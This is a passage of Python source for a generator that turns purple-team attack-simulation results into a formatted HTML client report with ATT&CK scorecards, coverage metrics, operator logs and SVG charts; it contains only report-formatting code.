"""Professional purple-team exercise report generator.

Produces a polished HTML report matching the format of real client
deliverables: cover page, executive summary, ATT&CK scorecard,
per-technique operator log, and appendix with heatmap.
"""

from __future__ import annotations

import html
import math
import random
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from attack_sim.common.attack_mapping import TACTICS, TACTIC_ORDER, tactic_name


# ---------------------------------------------------------------------------
# Data models for exercise results
# ---------------------------------------------------------------------------

@dataclass
class DetectionLayer:
    layer: str = ""
    product: str = ""
    role: str = ""


@dataclass
class SIEMRule:
    rule_id: str = ""
    description: str = ""


@dataclass
class TestCaseResult:
    test_number: int = 0
    test_name: str = ""
    technique_id: str = ""
    tactic: str = ""
    phase: str = ""
    phase_number: int = 0
    description: str = ""
    command: str = ""
    execution_status: str = ""
    outcome_edr: str = ""  # Blocked / Alerted / Not Detected
    outcome_siem: str = ""  # Alerted / Not Detected
    risk_level: str = ""  # High / Medium / Low
    blocked_by: str = ""
    mde_detection: str = ""
    recommendation: str = ""
    siem_rule: SIEMRule = field(default_factory=SIEMRule)


@dataclass
class EngagementMeta:
    client_name: str = "Demo Organization"
    report_date: str = "December 2026"
    hostname: str = "YOURHOST-WS01"
    domain: str = "yourorg.test"
    confidentiality: str = "External (Confidential)"
    detection_layers: list[DetectionLayer] = field(default_factory=list)


# ---------------------------------------------------------------------------
# Color palette and constants
# ---------------------------------------------------------------------------

_BLOCKED_COLOR = "#28a745"
_ALERTED_COLOR = "#17a2b8"
_NONE_COLOR = "#dc3545"
_HEADER_BG = "#4a154b"
_HEADER_BG2 = "#7b2d8e"
_TABLE_HEADER = "#4a154b"
_SECTION_COLOR = "#8b1a1a"
_SUB_SECTION = "#c0392b"
_TEXT = "#333333"
_BORDER = "#dddddd"


def _esc(val: Any) -> str:
    return html.escape(str(val))


def _outcome_color(outcome: str) -> str:
    o = outcome.lower().strip()
    if o == "blocked":
        return _BLOCKED_COLOR
    if o == "alerted":
        return _ALERTED_COLOR
    return _NONE_COLOR


def _risk_color(risk: str) -> str:
    r = risk.lower().strip()
    if r == "high":
        return "#dc3545"
    if r == "medium":
        return "#fd7e14"
    return "#28a745"


# ---------------------------------------------------------------------------
# Main report generator
# ---------------------------------------------------------------------------

class ExerciseReportGenerator:
    """Generate a professional HTML exercise report."""

    def generate(
        self,
        test_cases: list[TestCaseResult],
        meta: EngagementMeta,
        output_path: str,
    ) -> str:
        phases = self._group_by_phase(test_cases)
        metrics = self._compute_metrics(test_cases, phases)

        sections = [
            self._cover_page(meta),
            self._table_of_contents(),
            self._introduction(meta, metrics, test_cases),
            self._methodology(meta, metrics),
            self._scorecard(test_cases, metrics),
            self._key_metrics(metrics, test_cases),
            self._technique_breakdown(metrics),
            self._overall_evaluation(metrics, meta),
            self._siem_coverage(metrics, test_cases),
            self._operator_log(phases, test_cases),
            self._appendix(test_cases, metrics),
        ]

        page = self._wrap_html(meta, "\n".join(sections))
        Path(output_path).parent.mkdir(parents=True, exist_ok=True)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(page)
        return output_path

    # -- Grouping & metrics -------------------------------------------------

    def _group_by_phase(
        self, cases: list[TestCaseResult]
    ) -> dict[str, list[TestCaseResult]]:
        phases: dict[str, list[TestCaseResult]] = {}
        for tc in cases:
            phases.setdefault(tc.phase, []).append(tc)
        return phases

    def _compute_metrics(
        self,
        cases: list[TestCaseResult],
        phases: dict[str, list[TestCaseResult]],
    ) -> dict[str, Any]:
        total = len(cases)
        blocked = sum(1 for c in cases if c.outcome_edr.lower() == "blocked")
        alerted = sum(1 for c in cases if c.outcome_edr.lower() == "alerted")
        not_detected = total - blocked - alerted

        siem_detected = sum(
            1 for c in cases if c.outcome_siem.lower() == "alerted"
        )

        edr_coverage = ((blocked + alerted) / total * 100) if total else 0
        siem_coverage = (siem_detected / total * 100) if total else 0
        combined = 100.0 if (edr_coverage == 100 or siem_coverage == 100) else max(edr_coverage, siem_coverage)

        phase_list = sorted(phases.keys(), key=lambda p: self._phase_sort_key(p, cases))
        phase_metrics: list[dict[str, Any]] = []
        for phase_name in phase_list:
            pc = phases[phase_name]
            p_total = len(pc)
            p_blocked = sum(1 for c in pc if c.outcome_edr.lower() == "blocked")
            p_alerted = sum(1 for c in pc if c.outcome_edr.lower() == "alerted")
            p_none = p_total - p_blocked - p_alerted
            p_cov = ((p_blocked + p_alerted) / p_total * 100) if p_total else 0
            pn = pc[0].phase_number if pc else 0
            phase_metrics.append({
                "phase_number": pn,
                "phase_name": phase_name,
                "total": p_total,
                "blocked": p_blocked,
                "alerted": p_alerted,
                "not_detected": p_none,
                "coverage": round(p_cov, 1),
            })
        phase_metrics.sort(key=lambda x: x["phase_number"])

        return {
            "total": total,
            "blocked": blocked,
            "alerted": alerted,
            "not_detected": not_detected,
            "edr_coverage": round(edr_coverage, 1),
            "siem_coverage": round(siem_coverage, 1),
            "siem_detected": siem_detected,
            "combined_coverage": round(combined, 1),
            "phase_count": len(phases),
            "phases": phase_metrics,
        }

    def _phase_sort_key(self, phase_name: str, cases: list[TestCaseResult]) -> int:
        for c in cases:
            if c.phase == phase_name:
                return c.phase_number
        return 999

    # -- Sections -----------------------------------------------------------

    def _cover_page(self, meta: EngagementMeta) -> str:
        return f"""
<div class="cover-page">
  <div class="confidentiality">{_esc(meta.confidentiality)}</div>
  <div class="cover-content">
    <div class="client-name">{_esc(meta.client_name)}</div>
    <h1 class="cover-title">Attack Simulation / Purple-Team<br>Exercise Report</h1>
    <div class="cover-date">{_esc(meta.report_date)}</div>
  </div>
</div>"""

    def _table_of_contents(self) -> str:
        toc_items = [
            ("1.0", "Introduction", "8"),
            ("1.1", "Executive Summary", "8"),
            ("2.0", "Methodology", "9"),
            ("2.1", "Controlled Assessment Environment", "9"),
            ("2.2", "Technique-Based Testing Approach", "9"),
            ("2.3", "Tools and Frameworks Used", "9"),
            ("2.4", "Outcome Classification", "10"),
            ("2.5", "Detection Layers", "10"),
            ("2.6", "ATT&amp;CK Phase Coverage", "10"),
            ("3.0", "Attack Simulation Scorecard", "11"),
            ("4.0", "Key Metrics", "11"),
            ("4.1", "Risk Distribution", "12"),
            ("4.2", "Technique Detection Breakdown", "13"),
            ("5.0", "Overall Evaluation Summary", "14"),
            ("5.1", "SIEM Detection Coverage", "15"),
            ("6.0", "Attack Simulation -- Operator Log", "16"),
            ("A", "ATT&amp;CK Navigator Heatmap", ""),
            ("B", "Complete Test Case Listing", ""),
        ]
        rows = ""
        for num, title, _pg in toc_items:
            indent = "toc-sub" if "." in num and num[0].isdigit() else "toc-main"
            rows += f'<div class="{indent}"><span>{num} {title}</span></div>\n'
        return f"""
<div class="page-break">
  <h2 class="section-heading">Contents</h2>
  <div class="toc">{rows}</div>
</div>"""

    def _introduction(
        self, meta: EngagementMeta, metrics: dict[str, Any],
        cases: list[TestCaseResult],
    ) -> str:
        section_table = """
<table class="data-table">
<thead><tr><th>Section</th><th>Description</th></tr></thead>
<tbody>
<tr><td>Methodology</td><td>How the tests were conducted, tools used, outcome classification</td></tr>
<tr><td>Attack Simulation Scorecard</td><td>MITRE ATT&amp;CK technique heatmap with detection outcomes</td></tr>
<tr><td>Key Metrics</td><td>Detection coverage, risk distribution, per-phase breakdown</td></tr>
<tr><td>Overall Evaluation</td><td>EDR and SIEM detection summary with combined coverage</td></tr>
<tr><td>Operator Log</td><td>Detailed per-test evidence: command, screenshot, MDE alert, SIEM rule, outcome</td></tr>
<tr><td>Appendices</td><td>ATT&amp;CK heatmap, complete test case listing</td></tr>
</tbody></table>"""

        summary_table = f"""
<table class="data-table">
<thead><tr><th>Metric</th><th>Result</th></tr></thead>
<tbody>
<tr><td>Total Test Cases</td><td>{metrics['total']}</td></tr>
<tr><td>Blocked (Prevented)</td><td>{metrics['blocked']} ({metrics['blocked']/metrics['total']*100:.1f}%)</td></tr>
<tr><td>Alerted (Detected)</td><td>{metrics['alerted']} ({metrics['alerted']/metrics['total']*100:.1f}%)</td></tr>
<tr><td>Not Detected (EDR)</td><td>{metrics['not_detected']} ({metrics['not_detected']/metrics['total']*100:.1f}%)</td></tr>
<tr><td>MDE Detection Coverage</td><td>{metrics['edr_coverage']}%</td></tr>
<tr><td>SIEM Detection Coverage</td><td>{metrics['siem_coverage']}%</td></tr>
<tr><td>Combined EDR + SIEM Coverage</td><td>{metrics['combined_coverage']}%</td></tr>
</tbody></table>"""

        return f"""
<div class="page-break" id="sec-intro">
  <h2 class="section-heading">1.0 Introduction</h2>
  <p>This Attack Simulation Exercise was conducted to assess the effectiveness of
  {_esc(meta.client_name)}'s endpoint security controls against real-world adversarial
  techniques. The testing followed a structured approach aligned with the MITRE ATT&amp;CK
  Framework, ensuring that each action was mapped to a known tactic and technique used
  by threat actors.</p>
  <p>All {metrics['total']} simulations were executed on a dedicated endpoint provided by
  {_esc(meta.client_name)} (hostname {_esc(meta.hostname)}, domain {_esc(meta.domain)}).
  Testing was limited to this machine. No production servers were targeted.</p>
  <p>This report presents the results of the assessment and includes:</p>
  {section_table}

  <h3 class="subsection-heading">1.1 Executive Summary</h3>
  <p>Completed {metrics['total']} attack simulation test cases across {metrics['phase_count']}
  MITRE ATT&amp;CK phases on {_esc(meta.client_name)}'s endpoint ({_esc(meta.hostname)}).
  The assessment evaluated endpoint detection and SIEM capabilities against controlled
  adversarial techniques.</p>
  {summary_table}
</div>"""

    def _methodology(self, meta: EngagementMeta, metrics: dict[str, Any]) -> str:
        layer_rows = ""
        for dl in meta.detection_layers:
            layer_rows += f"<tr><td>{_esc(dl.layer)}</td><td>{_esc(dl.product)}</td><td>{_esc(dl.role)}</td></tr>\n"
        if not layer_rows:
            layer_rows = """
<tr><td>SIEM</td><td>Wazuh</td><td>Log aggregation, correlation rules, Sysmon integration</td></tr>
<tr><td>EDR</td><td>Microsoft Defender for Endpoint</td><td>Endpoint detection, automated response, AMSI, ASR rules</td></tr>
<tr><td>Firewall</td><td>Palo Alto Networks</td><td>Network-layer blocking</td></tr>
<tr><td>SWG</td><td>Zscaler</td><td>Web/DNS filtering</td></tr>
<tr><td>EPP</td><td>ThreatLocker</td><td>Application whitelisting, zero trust execution control</td></tr>"""

        phase_rows = ""
        for pm in metrics["phases"]:
            phase_rows += (
                f"<tr><td>{pm['phase_number']}</td>"
                f"<td>{_esc(pm['phase_name'])}</td>"
                f"<td>{pm['total']}</td></tr>\n"
            )

        return f"""
<div class="page-break" id="sec-method">
  <h2 class="section-heading">2.0 Methodology</h2>
  <p>We followed a structured and repeatable approach based on the MITRE ATT&amp;CK Framework.
  Every simulated action maps to a specific tactic and technique that real threat actors use.</p>

  <h3 class="subsection-heading">2.1 Controlled Assessment Environment</h3>
  <p>All tests ran on a dedicated endpoint provided by {_esc(meta.client_name)}
  ({_esc(meta.hostname)}, domain {_esc(meta.domain)}). No production servers were targeted.</p>

  <h3 class="subsection-heading">2.2 Technique-Based Testing Approach</h3>
  <p>Each test followed this process:</p>
  <ol>
    <li>Preparation - identify the MITRE technique and confirm setup.</li>
    <li>Execution - run the test using Atomic Red Team scripts.</li>
    <li>Observation - check how endpoint security responded.</li>
    <li>Documentation - capture logs and detection outcomes.</li>
  </ol>

  <h3 class="subsection-heading">2.3 Tools and Frameworks Used</h3>
  <table class="data-table">
  <thead><tr><th>Tool</th><th>Purpose</th></tr></thead>
  <tbody>
  <tr><td>MITRE ATT&amp;CK</td><td>Adversary technique taxonomy and test coverage mapping</td></tr>
  <tr><td>Atomic Red Team</td><td>Open-source technique emulation library</td></tr>
  <tr><td>PowerShell</td><td>Test execution engine and automation scripts</td></tr>
  <tr><td>Python</td><td>Custom orchestration, detection cross-referencing, and reporting</td></tr>
  <tr><td>VECTR</td><td>Purple team exercise tracking, outcome recording, and resilience metrics</td></tr>
  <tr><td>Windows Utilities</td><td>Native administrative commands (systeminfo, whoami, ipconfig, sc query, net accounts)</td></tr>
  </tbody></table>

  <h3 class="subsection-heading">2.4 Outcome Classification</h3>
  <p><strong style="color:{_BLOCKED_COLOR}">Blocked</strong> - the technique was prevented by
  endpoint security (ASR rules, AMSI, AV engine) before it could execute.</p>
  <p><strong style="color:{_ALERTED_COLOR}">Alerted</strong> - the technique ran but was detected
  and an alert was raised by the EDR.</p>
  <p><strong style="color:{_NONE_COLOR}">Not Detected</strong> - the technique ran without an EDR
  alert. These are typically basic enumeration commands covered by SIEM rules.</p>

  <h3 class="subsection-heading">2.5 Detection Layers</h3>
  <table class="data-table">
  <thead><tr><th>Layer</th><th>Product</th><th>Role</th></tr></thead>
  <tbody>{layer_rows}</tbody></table>

  <h3 class="subsection-heading">2.6 ATT&amp;CK Phase Coverage</h3>
  <p>The exercise covered {metrics['phase_count']} ATT&amp;CK phases with {metrics['total']} test cases:</p>
  <table class="data-table">
  <thead><tr><th>Phase</th><th>ATT&amp;CK Tactic</th><th>Tests</th></tr></thead>
  <tbody>{phase_rows}</tbody></table>
</div>"""

    def _scorecard(
        self, cases: list[TestCaseResult], metrics: dict[str, Any]
    ) -> str:
        # Build a grid of techniques organized by tactic
        tactic_groups: dict[str, list[TestCaseResult]] = {}
        for c in cases:
            tactic_groups.setdefault(c.phase, []).append(c)

        grid_cells = ""
        for pm in metrics["phases"]:
            phase_name = pm["phase_name"]
            tcs = tactic_groups.get(phase_name, [])
            cells = ""
            for tc in tcs:
                bg = _outcome_color(tc.outcome_edr)
                cells += (
                    f'<div class="sc-cell" style="background:{bg}">'
                    f'<span class="sc-id">{_esc(tc.technique_id)}</span>'
                    f'</div>'
                )
            grid_cells += f"""
<div class="sc-row">
  <div class="sc-label">{_esc(phase_name)}</div>
  <div class="sc-cells">{cells}</div>
</div>"""

        return f"""
<div class="page-break" id="sec-scorecard">
  <h2 class="section-heading">3.0 Attack Simulation Scorecard</h2>
  <p>Below is the scorecard mapping every test to its MITRE ATT&amp;CK phase across the full kill chain.</p>
  <div class="scorecard-grid">{grid_cells}</div>
  <div class="legend-row">
    <span class="legend-item"><span class="legend-swatch" style="background:{_BLOCKED_COLOR}"></span> Blocked</span>
    <span class="legend-item"><span class="legend-swatch" style="background:{_ALERTED_COLOR}"></span> Alerted</span>
    <span class="legend-item"><span class="legend-swatch" style="background:{_NONE_COLOR}"></span> Not Detected</span>
  </div>
</div>"""

    def _key_metrics(self, metrics: dict[str, Any], cases: list[TestCaseResult]) -> str:
        summary_table = f"""
<table class="data-table">
<thead><tr><th>Metric</th><th>Count</th></tr></thead>
<tbody>
<tr><td>ATT&amp;CK Phases</td><td>{metrics['phase_count']}</td></tr>
<tr><td>Total Test Cases</td><td>{metrics['total']}</td></tr>
<tr><td>Blocked (Prevented)</td><td>{metrics['blocked']}</td></tr>
<tr><td>Alerted (Detected)</td><td>{metrics['alerted']}</td></tr>
<tr><td>Not Detected</td><td>{metrics['not_detected']}</td></tr>
<tr><td>Detection Coverage (%)</td><td>{metrics['edr_coverage']}%</td></tr>
</tbody></table>"""

        pie_svg = self._pie_chart(
            metrics["blocked"], metrics["alerted"], metrics["not_detected"],
            metrics["edr_coverage"],
        )

        risk_table = """
<table class="data-table">
<thead><tr><th>Risk Level</th><th>Meaning</th></tr></thead>
<tbody>
<tr><td><span style="color:#dc3545;font-weight:700">High</span></td>
<td>Critical attack chain stages: credential theft, lateral movement, data destruction,
exfiltration - highest organizational impact regardless of outcome</td></tr>
<tr><td><span style="color:#fd7e14;font-weight:700">Medium</span></td>
<td>Moderate attack chain stages: execution, persistence, privilege escalation, defense evasion,
collection - significant but not immediately critical</td></tr>
<tr><td><span style="color:#28a745;font-weight:700">Low</span></td>
<td>Early or supporting attack chain stages: initial access vectors, discovery enumeration,
command and control setup - lower inherent impact</td></tr>
</tbody></table>"""

        return f"""
<div class="page-break" id="sec-metrics">
  <h2 class="section-heading">4.0 Key Metrics</h2>
  <p>Summary of detection results across all test cases.</p>
  {summary_table}

  <h3 class="subsection-heading" style="text-align:center">Threat Resilience Metric</h3>
  <div style="text-align:center;margin:1rem 0">
    <strong style="font-size:1.5rem;color:{_HEADER_BG}">{metrics['edr_coverage']}%</strong>
  </div>
  <div style="text-align:center">{pie_svg}</div>

  <h3 class="subsection-heading">4.1 Risk Distribution</h3>
  <p>Each test case is assigned a risk level based on the inherent impact of the MITRE ATT&amp;CK
  tactic being tested.</p>
  {risk_table}
</div>"""

    def _technique_breakdown(self, metrics: dict[str, Any]) -> str:
        rows = ""
        for pm in metrics["phases"]:
            rows += (
                f"<tr><td>{_esc(pm['phase_name'])}</td>"
                f"<td>{pm['total']}</td>"
                f"<td>{pm['blocked']}</td>"
                f"<td>{pm['alerted']}</td>"
                f"<td>{pm['not_detected']}</td>"
                f"<td>{pm['coverage']}%</td></tr>\n"
            )
        totals = metrics
        rows += (
            f'<tr class="total-row"><td>Total</td>'
            f"<td>{totals['total']}</td>"
            f"<td>{totals['blocked']}</td>"
            f"<td>{totals['alerted']}</td>"
            f"<td>{totals['not_detected']}</td>"
            f"<td>{totals['edr_coverage']}%</td></tr>"
        )

        bar_svg = self._stacked_bar_chart(metrics["phases"])

        return f"""
<div class="page-break" id="sec-breakdown">
  <h3 class="subsection-heading">4.2 Technique Detection Breakdown (Per ATT&amp;CK Phase)</h3>
  <table class="data-table">
  <thead><tr>
    <th>ATT&amp;CK Phase</th><th>Tests</th><th>Blocked</th>
    <th>Alerted</th><th>Not Detected</th><th>Coverage</th>
  </tr></thead>
  <tbody>{rows}</tbody></table>

  <p style="text-align:center;margin-top:1.5rem;font-style:italic;color:#666">
    Figure: Outcome Distribution by ATT&amp;CK Phase</p>
  <div style="text-align:center">{bar_svg}</div>
</div>"""

    def _overall_evaluation(self, metrics: dict[str, Any], meta: EngagementMeta) -> str:
        progress_svg = self._progress_bars(metrics["phases"])

        return f"""
<div class="page-break" id="sec-eval">
  <h2 class="section-heading">5.0 Overall Evaluation Summary</h2>
  <p>We ran {metrics['total']} test cases across {metrics['phase_count']} phases.
  The EDR blocked or alerted on {metrics['blocked'] + metrics['alerted']} of {metrics['total']}
  tests ({metrics['edr_coverage']}%). Of these, {metrics['blocked']} were actively blocked
  (execution prevented by AMSI, ASR rules, GPO restrictions, or AV) and {metrics['alerted']}
  generated alerts (attack detected but executed). The {metrics['not_detected']} undetected
  tests are typically Discovery enumeration commands (systeminfo, whoami, ipconfig, sc query)
  which are expected EDR gaps.</p>

  <p style="text-align:center;font-style:italic;color:#666;margin-top:1.5rem">
    Figure: Campaign Progress and Outcome Breakdown</p>
  <div style="text-align:center">{progress_svg}</div>
</div>"""

    def _siem_coverage(self, metrics: dict[str, Any], cases: list[TestCaseResult]) -> str:
        siem_table = f"""
<table class="data-table">
<thead><tr><th>Metric</th><th>Count</th></tr></thead>
<tbody>
<tr><td>ATT&amp;CK Phases</td><td>{metrics['phase_count']}</td></tr>
<tr><td>Total Test Cases</td><td>{metrics['total']}</td></tr>
<tr><td>SIEM Detected</td><td>{metrics['siem_detected']}</td></tr>
<tr><td>Not Detected</td><td>{metrics['total'] - metrics['siem_detected']}</td></tr>
<tr><td>SIEM Coverage (%)</td><td>{metrics['siem_coverage']}%</td></tr>
</tbody></table>"""

        return f"""
<div class="page-break" id="sec-siem">
  <h3 class="subsection-heading">5.1 SIEM Detection Coverage</h3>
  <p>The SIEM generated alerts for {metrics['siem_detected']} of {metrics['total']} test cases
  during the exercise window.</p>
  {siem_table}
</div>"""

    def _operator_log(
        self,
        phases: dict[str, list[TestCaseResult]],
        all_cases: list[TestCaseResult],
    ) -> str:
        sorted_phases = sorted(
            phases.items(),
            key=lambda x: x[1][0].phase_number if x[1] else 999,
        )

        sections = ""
        for phase_name, cases in sorted_phases:
            pn = cases[0].phase_number if cases else 0

            # Phase summary table
            summary_rows = ""
            for tc in cases:
                oc = _outcome_color(tc.outcome_edr)
                rc = _risk_color(tc.risk_level)
                summary_rows += (
                    f"<tr><td>{_esc(tc.phase)}</td>"
                    f"<td>{tc.test_number}. {_esc(tc.test_name)}</td>"
                    f"<td>{_esc(tc.technique_id)}</td>"
                    f"<td>{_esc(tc.phase)}</td>"
                    f'<td style="color:{oc};font-weight:700">{_esc(tc.outcome_edr)}</td>'
                    f'<td style="color:{rc};font-weight:700">{_esc(tc.risk_level)}</td></tr>\n'
                )

            # Individual test details
            test_details = ""
            for tc in cases:
                oc = _outcome_color(tc.outcome_edr)
                rc = _risk_color(tc.risk_level)
                siem_oc = _outcome_color(tc.outcome_siem)

                siem_cell = ""
                if tc.siem_rule.rule_id:
                    siem_cell = (
                        f"<strong>Rule ID: {_esc(tc.siem_rule.rule_id)}</strong> | "
                        f"<strong>Rule Description:</strong> {_esc(tc.siem_rule.description)}"
                    )
                else:
                    siem_cell = "No SIEM rule matched"

                test_details += f"""
<div class="test-case-detail">
  <h4 class="test-case-title">{tc.test_number}. {_esc(tc.test_name)}</h4>
  <table class="detail-table">
  <tr><td class="dt-label">MITRE ID</td><td>{_esc(tc.technique_id)}</td></tr>
  <tr><td class="dt-label">Description</td><td>{_esc(tc.description)}</td></tr>
  <tr><td class="dt-label">Execution Status</td><td>{_esc(tc.execution_status)}</td></tr>
  <tr><td class="dt-label">Command</td><td><code>{_esc(tc.command)}</code></td></tr>
  <tr><td class="dt-label">MDE Detection</td><td>{_esc(tc.mde_detection)}</td></tr>
  <tr><td class="dt-label">Outcome (EDR)</td>
      <td style="color:{oc};font-weight:700">{_esc(tc.outcome_edr)}</td></tr>
  <tr><td class="dt-label">Risk Level</td>
      <td style="color:{rc};font-weight:700">{_esc(tc.risk_level)}</td></tr>
  <tr><td class="dt-label">Blocked By</td><td>{_esc(tc.blocked_by)}</td></tr>
  <tr><td class="dt-label">Recommendation</td><td>{_esc(tc.recommendation)}</td></tr>
  <tr><td class="dt-label">Outcome (SIEM)</td>
      <td style="color:{siem_oc};font-weight:700">{_esc(tc.outcome_siem)}</td></tr>
  <tr><td class="dt-label">SIEM Detection</td><td>{siem_cell}</td></tr>
  </table>
</div>"""

            sections += f"""
<div class="page-break">
  <h3 class="phase-heading">Phase {pn}: {_esc(phase_name)}</h3>
  <h4 class="subsection-heading">Phase Summary</h4>
  <table class="data-table">
  <thead><tr>
    <th>Campaign</th><th>Test Case</th><th>Technique</th>
    <th>Phase/Tactic</th><th>Outcome</th><th>Risk</th>
  </tr></thead>
  <tbody>{summary_rows}</tbody></table>
  {test_details}
</div>"""

        return f"""
<div id="sec-oplog">
  <h2 class="section-heading">6.0 Attack Simulation -- Operator Log</h2>
  {sections}
</div>"""

    def _appendix(
        self, cases: list[TestCaseResult], metrics: dict[str, Any]
    ) -> str:
        heatmap = self._attack_navigator_heatmap(cases)

        listing_rows = ""
        for tc in cases:
            oc = _outcome_color(tc.outcome_edr)
            rc = _risk_color(tc.risk_level)
            listing_rows += (
                f"<tr><td>{tc.test_number}</td>"
                f"<td>{_esc(tc.test_name)}</td>"
                f"<td>{_esc(tc.technique_id)}</td>"
                f"<td>{_esc(tc.phase)}</td>"
                f'<td style="color:{oc};font-weight:700">{_esc(tc.outcome_edr)}</td>'
                f'<td style="color:{rc};font-weight:700">{_esc(tc.risk_level)}</td></tr>\n'
            )

        return f"""
<div class="page-break" id="sec-appendix">
  <h2 class="section-heading">Appendix A: ATT&amp;CK Navigator Heatmap</h2>
  <div style="text-align:center;overflow-x:auto">{heatmap}</div>

  <h2 class="section-heading" style="margin-top:3rem">Appendix B: Complete Test Case Listing</h2>
  <table class="data-table">
  <thead><tr>
    <th>#</th><th>Test Case</th><th>Technique</th>
    <th>Phase</th><th>Outcome</th><th>Risk</th>
  </tr></thead>
  <tbody>{listing_rows}</tbody></table>
</div>"""

    # -- SVG Chart generators -----------------------------------------------

    def _pie_chart(
        self, blocked: int, alerted: int, not_detected: int, coverage: float
    ) -> str:
        total = blocked + alerted + not_detected
        if total == 0:
            return ""

        cx, cy, r = 180, 180, 140
        segments = [
            (blocked / total, _BLOCKED_COLOR, f"Blocked: {blocked}"),
            (alerted / total, _ALERTED_COLOR, f"Alerted: {alerted}"),
            (not_detected / total, _NONE_COLOR, f"None: {not_detected}"),
        ]

        svg = f'<svg width="360" height="420" xmlns="http://www.w3.org/2000/svg">'
        offset = -0.25  # start at top

        for pct, color, _label in segments:
            if pct <= 0:
                continue
            if pct >= 1.0:
                svg += f'<circle cx="{cx}" cy="{cy}" r="{r}" fill="{color}"/>'
                continue

            start_angle = offset * 2 * math.pi
            end_angle = (offset + pct) * 2 * math.pi
            large = 1 if pct > 0.5 else 0

            x1 = cx + r * math.cos(start_angle)
            y1 = cy + r * math.sin(start_angle)
            x2 = cx + r * math.cos(end_angle)
            y2 = cy + r * math.sin(end_angle)

            svg += (
                f'<path d="M {cx} {cy} L {x1:.1f} {y1:.1f} '
                f'A {r} {r} 0 {large} 1 {x2:.1f} {y2:.1f} Z" fill="{color}"/>'
            )
            offset += pct

        # Labels
        ly = 370
        for i, (pct, color, label) in enumerate(segments):
            if pct <= 0:
                continue
            lx = 20 + i * 130
            svg += f'<rect x="{lx}" y="{ly}" width="14" height="14" rx="2" fill="{color}"/>'
            svg += (
                f'<text x="{lx + 20}" y="{ly + 11}" font-size="12" '
                f'fill="{_TEXT}" font-family="Segoe UI,sans-serif">{label} '
                f'({pct*100:.1f}%)</text>'
            )

        svg += "</svg>"
        return svg

    def _stacked_bar_chart(self, phase_metrics: list[dict[str, Any]]) -> str:
        if not phase_metrics:
            return ""

        bar_h = 24
        gap = 6
        label_w = 180
        chart_w = 500
        pad = 20
        total_h = pad + len(phase_metrics) * (bar_h + gap) + pad + 30
        total_w = label_w + chart_w + pad

        max_total = max((pm["total"] for pm in phase_metrics), default=1) or 1

        svg = f'<svg width="{total_w}" height="{total_h}" xmlns="http://www.w3.org/2000/svg">'

        for i, pm in enumerate(phase_metrics):
            y = pad + i * (bar_h + gap)
            svg += (
                f'<text x="{label_w - 8}" y="{y + bar_h // 2 + 4}" '
                f'text-anchor="end" fill="{_TEXT}" font-size="11" '
                f'font-family="Segoe UI,sans-serif">{_esc(pm["phase_name"])}</text>'
            )

            x_offset = label_w
            for count, color in [
                (pm["blocked"], _BLOCKED_COLOR),
                (pm["alerted"], _ALERTED_COLOR),
                (pm["not_detected"], _NONE_COLOR),
            ]:
                if count <= 0:
                    continue
                w = max(int((count / max_total) * (chart_w - 40)), 8)
                svg += (
                    f'<rect x="{x_offset}" y="{y}" width="{w}" height="{bar_h}" '
                    f'fill="{color}"/>'
                )
                if w > 20:
                    svg += (
                        f'<text x="{x_offset + w // 2}" y="{y + bar_h // 2 + 4}" '
                        f'text-anchor="middle" fill="white" font-size="10" '
                        f'font-weight="700">{count}</text>'
                    )
                x_offset += w

        # Legend
        ly = total_h - 20
        for li, (label, color) in enumerate([
            ("Blocked", _BLOCKED_COLOR),
            ("Alerted", _ALERTED_COLOR),
            ("Not Detected", _NONE_COLOR),
        ]):
            lx = label_w + li * 140
            svg += f'<rect x="{lx}" y="{ly}" width="12" height="12" rx="2" fill="{color}"/>'
            svg += (
                f'<text x="{lx + 16}" y="{ly + 10}" font-size="10" '
                f'fill="{_TEXT}" font-family="Segoe UI,sans-serif">{label}</text>'
            )

        svg += "</svg>"
        return svg

    def _progress_bars(self, phase_metrics: list[dict[str, Any]]) -> str:
        if not phase_metrics:
            return ""

        row_h = 36
        gap = 8
        label_w = 180
        bar_w = 200
        gap_between = 20
        pad = 20
        total_h = pad + len(phase_metrics) * (row_h + gap) + pad
        total_w = label_w + bar_w + gap_between + bar_w + pad + 20

        svg = f'<svg width="{total_w}" height="{total_h}" xmlns="http://www.w3.org/2000/svg">'

        # Headers
        svg += (
            f'<text x="{label_w + bar_w // 2}" y="14" text-anchor="middle" '
            f'fill="#666" font-size="10" font-weight="700">Progress</text>'
        )
        svg += (
            f'<text x="{label_w + bar_w + gap_between + bar_w // 2}" y="14" '
            f'text-anchor="middle" fill="#666" font-size="10" font-weight="700">Outcome</text>'
        )

        for i, pm in enumerate(phase_metrics):
            y = pad + 10 + i * (row_h + gap)
            name = pm["phase_name"]

            svg += (
                f'<text x="{label_w - 8}" y="{y + row_h // 2 + 4}" '
                f'text-anchor="end" fill="{_TEXT}" font-size="11" '
                f'font-family="Segoe UI,sans-serif">{_esc(name)}</text>'
            )

            # Progress bar (always 100%)
            svg += (
                f'<rect x="{label_w}" y="{y + 4}" width="{bar_w}" height="{row_h - 8}" '
                f'rx="4" fill="{_HEADER_BG}" opacity="0.7"/>'
            )
            svg += (
                f'<text x="{label_w + bar_w // 2}" y="{y + row_h // 2 + 4}" '
                f'text-anchor="middle" fill="white" font-size="10" font-weight="700">100%</text>'
            )

            # Outcome bar
            ox = label_w + bar_w + gap_between
            total = pm["total"] or 1
            blocked_w = int((pm["blocked"] / total) * bar_w)
            alerted_w = int((pm["alerted"] / total) * bar_w)
            none_w = bar_w - blocked_w - alerted_w

            curr_x = ox
            for w, color in [(blocked_w, _BLOCKED_COLOR), (alerted_w, _ALERTED_COLOR), (none_w, _NONE_COLOR)]:
                if w <= 0:
                    continue
                svg += (
                    f'<rect x="{curr_x}" y="{y + 4}" width="{w}" height="{row_h - 8}" '
                    f'fill="{color}"/>'
                )
                if w > 25:
                    pct = round(w / bar_w * 100)
                    svg += (
                        f'<text x="{curr_x + w // 2}" y="{y + row_h // 2 + 4}" '
                        f'text-anchor="middle" fill="white" font-size="9" '
                        f'font-weight="700">{pct}%</text>'
                    )
                curr_x += w

        svg += "</svg>"
        return svg

    def _attack_navigator_heatmap(self, cases: list[TestCaseResult]) -> str:
        # Group by tactic
        tactic_map: dict[str, list[TestCaseResult]] = {}
        for c in cases:
            tactic_map.setdefault(c.phase, []).append(c)

        col_w = 90
        cell_h = 28
        pad = 20
        header_h = 30

        # Find max column height
        max_items = max((len(v) for v in tactic_map.values()), default=1)
        tactics_list = sorted(tactic_map.keys(), key=lambda t: self._phase_sort_key(t, cases))

